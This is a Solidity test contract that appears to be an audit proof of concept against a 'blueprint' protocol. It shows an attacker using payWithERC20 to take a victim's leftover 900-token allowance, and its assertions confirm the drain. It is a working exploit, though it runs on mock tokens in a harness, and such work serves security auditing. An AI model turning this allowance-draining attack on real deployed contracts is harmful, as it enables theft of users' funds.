// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L01_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;

    function _setup() internal {
        victim = address(0xBEEF);
        attacker = address(0xA77AC);

        // Admin enables token and sets create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves protocol for 1000 tokens
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim uses 100 tokens via normal userTopUp, leaving 900 residual allowance
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        uint256 residual = mockToken.allowance(victim, address(blueprint));
        assertEq(residual, 900e18, "expected residual allowance");

        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker front-runs victim's pending approve(2000) by spending residual allowance
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), residual, victim, attacker);

        uint256 attackerAfter = mockToken.balanceOf(attacker);
        uint256 victimAfter = mockToken.balanceOf(victim);

        assertEq(attackerAfter - attackerBefore, 900e18, "attacker did not drain residual allowance");
        assertEq(victimBefore - victimAfter, 900e18, "victim did not lose residual tokens");
    }
}
